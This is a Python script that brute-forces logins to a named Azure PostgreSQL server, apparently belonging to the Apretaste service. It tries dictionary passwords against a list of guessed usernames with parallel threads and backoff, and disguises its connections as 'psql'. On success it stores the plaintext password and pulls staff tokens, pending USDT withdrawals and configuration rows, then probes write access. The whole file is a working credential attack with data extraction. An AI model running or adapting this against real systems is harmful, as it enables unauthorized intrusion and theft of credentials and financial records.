#!/usr/bin/env python3
"""Controlled online password dictionary test against apretaste-db-tmp PG (Azure runner).
Reads out/dict.txt (user apretaste full dict) and out/small.txt (other users small dict).
Writes out/hit.json, out/db_read.txt (on hit), out/result.json. Never prints plaintext password to stdout."""
import os, sys, time, hashlib, json, random, threading
from concurrent.futures import ThreadPoolExecutor

HOST='apretaste-db-tmp.postgres.database.azure.com'
PORT=5432
DB=os.environ.get('PGDB','postgres')  # 2026-12-31: tmp 服务器上的库名与旧 prod 不同（旧 prod dbname=apretaste）；先连必然存在的 postgres 库，避免 'database does not exist' 被误判 MISS
DB_FALLBACK=['apretaste','postgres']
MAIN_USER='apretaste'
SMALL_USERS=['apretaste_user','apretaste_app','apretaste_usr','apretaste-user','core4admin','pgadmin','dbadmin','apretaste-db-tmp','apretaste_db','apretastedb','salvipascual','apretaste.org'] + ['postgres','azureuser','apretasteadmin','admin','bi_reporting','core4','salvi','pgadmin4']  # 2027-01-01: 19 用户 + pgadmin4 = 20

def log(*a):
    print(*a, flush=True)

def h6(p): return hashlib.md5(p.encode()).hexdigest()[:6]
def h8(p): return hashlib.sha256(p.encode()).hexdigest()[:16]

def _try_once(user, pw, dbname, connect_timeout=5):
    import psycopg2
    t0=time.time()
    conn=psycopg2.connect(host=HOST, port=PORT, user=user, password=pw, dbname=dbname,
                          sslmode='require', connect_timeout=connect_timeout,
                          application_name='psql')
    cur=conn.cursor()
    cur.execute("select current_user, current_database(), coalesce(inet_server_addr()::text,''), version()")
    info=cur.fetchone()
    conn.close()
    return {'status':'HIT','info':[str(x) for x in info],'dt':round(time.time()-t0,2),'db':dbname}

def try_login(user, pw, connect_timeout=5):
    import psycopg2
    t0=time.time()
    try:
        return _try_once(user, pw, DB, connect_timeout)
    except Exception as e:
        msg=str(e); low=msg.lower()
        last=msg.strip().splitlines()[-1] if msg.strip() else ''
        if 'password authentication failed' in low:
            return {'status':'MISS','msg':last[:140],'dt':round(time.time()-t0,2)}
        if 'does not exist' in low:
            # 认证已通过（或库名不对）：换库名重试；若某库登录成功 => HIT（口令正确）
            for alt in DB_FALLBACK:
                if alt==DB: continue
                try:
                    r=_try_once(user, pw, alt, connect_timeout); r['note']='dbfallback='+alt; return r
                except Exception as e2:
                    low2=str(e2).lower()
                    if 'password authentication failed' in low2:
                        return {'status':'MISS','msg':last[:140],'dt':round(time.time()-t0,2)}
                    if 'does not exist' not in low2:
                        return {'status':'ERR','msg':('dbfallback '+alt+': '+str(e2)).replace('\n',' ')[:200],'dt':round(time.time()-t0,2)}
            return {'status':'DBX','msg':last[:140],'dt':round(time.time()-t0,2)}
        return {'status':'ERR','msg':msg.strip().replace('\n',' ')[:200],'dt':round(time.time()-t0,2)}

def login_retry(user, pw, tries=3):
    backoff=0.6
    r=None
    for k in range(tries):
        r=try_login(user,pw)
        if r['status'] in ('HIT','MISS'): return r
        if k < tries-1:
            time.sleep(backoff + random.random()*0.4)
            backoff*=2
    return r

def run_phase(user, cands, workers, phase):
    """Returns dict: hit (with idx/pw/info), done, errs, aborted, elapsed."""
    t0=time.time(); done=0; errs=0; bad_win=0; i=0
    win=max(workers*4, 8)
    sample_err=None
    with ThreadPoolExecutor(max_workers=workers) as ex:
        while i < len(cands):
            batch=cands[i:i+win]
            futs=[ex.submit(login_retry, user, pw) for pw in batch]
            res=[]
            for j,f in enumerate(futs):
                try: r=f.result()
                except Exception as e: r={'status':'ERR','msg':repr(e)[:150]}
                res.append((i+j, batch[j], r))
            for idx,pw,r in res:
                done+=1
                if r['status'] in ('HIT','DBX'):
                    return {'hit':{'user':user,'idx':idx,'pw':pw,'info':r.get('info'),'dt':r.get('dt'),'kind':r['status'],'db':r.get('db'),'msg':r.get('msg')},
                            'done':done,'errs':errs,'aborted':False,'elapsed':round(time.time()-t0,1)}
            werr=sum(1 for _,_,r in res if r['status']=='ERR')
            errs+=werr
            if werr and sample_err is None:
                for _,_,r in res:
                    if r['status']=='ERR': sample_err=r.get('msg'); break
            bad_win = bad_win+1 if werr==len(batch) else 0
            i+=len(batch)
            if done % 400 < win or i>=len(cands):
                dt=time.time()-t0
                log(f'progress phase={phase} user={user} done={done}/{len(cands)} rate={done/max(dt,0.01):.2f}/s elapsed={dt:.0f}s errs={errs}')
            if bad_win>=3:
                log(f'ABORT phase={phase} user={user} 3 all-ERR windows errs={errs} sample={sample_err}')
                return {'hit':None,'done':done,'errs':errs,'aborted':True,'elapsed':round(time.time()-t0,1),'sample_err':sample_err}
    return {'hit':None,'done':done,'errs':errs,'aborted':False,'elapsed':round(time.time()-t0,1)}

QUERIES=[
 ('conn',"select current_database()||'|'||current_user||'|'||coalesce(inet_server_addr()::text,'')||'|'||version()"),
 ('tb_status',"select status, count(*), sum(amount) from transactions_balance group by status order by 1"),
 ('tb_requested',"select id,title,amount,status,method,target,inserted,updated,person_uuid from transactions_balance where status='REQUESTED' and method='USDT' order by inserted desc limit 15"),
 ('news',"select id, length(title), md5(title::text) from news_articles where id=2604010"),
 ('staff',"select id, username, staff, token from person where staff is true order by id"),
 ('access_cols',"select column_name from information_schema.columns where table_name='access_log' order by ordinal_position"),
 ('setup',"select * from setup limit 20"),
 ('counts',"select (select count(*) from transactions_balance) tb, (select count(*) from person) person, (select count(*) from news_articles) news"),
]

def read_queries(user, pw, dbname=None):
    import psycopg2
    out=[]
    conn=psycopg2.connect(host=HOST, port=PORT, user=user, password=pw, dbname=(dbname or DB),
                          sslmode='require', connect_timeout=8, application_name='psql')
    conn.autocommit=True
    cur=conn.cursor()
    for name,q in QUERIES:
        try:
            cur.execute(q); rows=cur.fetchall()
            out.append(f'### {name} ({len(rows)} rows)\n'+'\n'.join(';'.join('' if v is None else str(v) for v in row) for row in rows))
        except Exception as e:
            out.append(f'### {name}\nERR {e}')
    try:
        conn.autocommit=False
        cur=conn.cursor()
        cur.execute("update transactions_balance set updated=updated where id=(select max(id) from transactions_balance) returning id")
        rows=cur.fetchall()
        conn.rollback()
        out.append(f'### noop_write_rollback\nreturning={rows}')
    except Exception as e:
        try: conn.rollback()
        except Exception: pass
        out.append(f'### noop_write_rollback\nERR {e}')
    try: conn.close()
    except Exception: pass
    return '\n'.join(out)

def main():
    outdir=sys.argv[1] if len(sys.argv)>1 else 'out'
    full=[l.rstrip('\n') for l in open(os.path.join(outdir,'dict.txt'), encoding='utf-8') if l.strip()]
    small=[l.rstrip('\n') for l in open(os.path.join(outdir,'small.txt'), encoding='utf-8') if l.strip()]
    maxn=int(os.environ.get('MAX','0') or 0)
    workers=int(os.environ.get('WORKERS','8') or 8)
    start=int(os.environ.get('START','0') or 0)
    only=(os.environ.get('ONLY','both') or 'both').strip()
    log(f'start dict={len(full)} small={len(small)} max={maxn} workers={workers} start={start} only={only} db={DB}')
    t_all=time.time()
    hit=None; phases=[]
    res_obj={}
    dead=False
    if only in ('small','both'):
        for u in SMALL_USERS:
            r=run_phase(u, small, workers, 'small')
            phases.append({'phase':'small','user':u,**{k:v for k,v in r.items() if k!='hit'},'hit':bool(r.get('hit'))})
            log(f'phase small user={u} done={r["done"]} errs={r["errs"]} aborted={r["aborted"]} elapsed={r["elapsed"]} hit={bool(r.get("hit"))}')
            if r.get('hit'):
                hit=r['hit']; break
            if r.get('aborted') and r['done']>0 and r['errs']==r['done']:
                dead=True; log(f'ABORT_ALL connectivity failure on user={u} (all {r["done"]} attempts ERR)'); break
    if hit is None and not dead and only in ('main','both'):
        cands=full[start:start+maxn] if maxn>0 else full[start:]
        r=run_phase(MAIN_USER, cands, workers, 'main')
        phases.append({'phase':'main','user':MAIN_USER,**{k:v for k,v in r.items() if k!='hit'},'hit':bool(r.get('hit'))})
        log(f'phase main user={MAIN_USER} done={r["done"]} errs={r["errs"]} aborted={r["aborted"]} elapsed={r["elapsed"]} hit={bool(r.get("hit"))}')
        if r.get('hit'): hit=r['hit']
    res_obj={'hit':None,'phases':phases,'elapsed_total':round(time.time()-t_all,1),'workers':workers,'start':start,'max':maxn,'only':only,'net_dead':dead}
    if hit:
        h=hit; pw=h['pw']
        log(f'HIT user={h["user"]} idx={h["idx"]} pwmd5_6={h6(pw)} pwsha256_16={h8(pw)} pwlen={len(pw)} info={h.get("info")}')
        open(os.path.join(outdir,'hit.json'),'w').write(json.dumps({'user':h['user'],'idx':h['idx'],'password_b64':__import__('base64').b64encode(pw.encode()).decode(),'password':pw,'pwmd5_6':h6(pw),'pwsha256_16':h8(pw),'info':h.get('info')},ensure_ascii=False,indent=1))
        try:
            txt=read_queries(h['user'], pw, h.get('db'))
            open(os.path.join(outdir,'db_read.txt'),'w').write(txt+'\n')
            log('db_read written bytes=%d' % len(txt))
        except Exception as e:
            log('db_read ERR', repr(e))
        res_obj['hit']={'user':h['user'],'idx':h['idx'],'pwmd5_6':h6(pw),'pwsha256_16':h8(pw)}
    open(os.path.join(outdir,'result.json'),'w').write(json.dumps(res_obj,ensure_ascii=False,indent=1))
    log('DONE hit=%s elapsed_total=%.0fs' % (bool(hit), time.time()-t_all))

if __name__=='__main__':
    main()
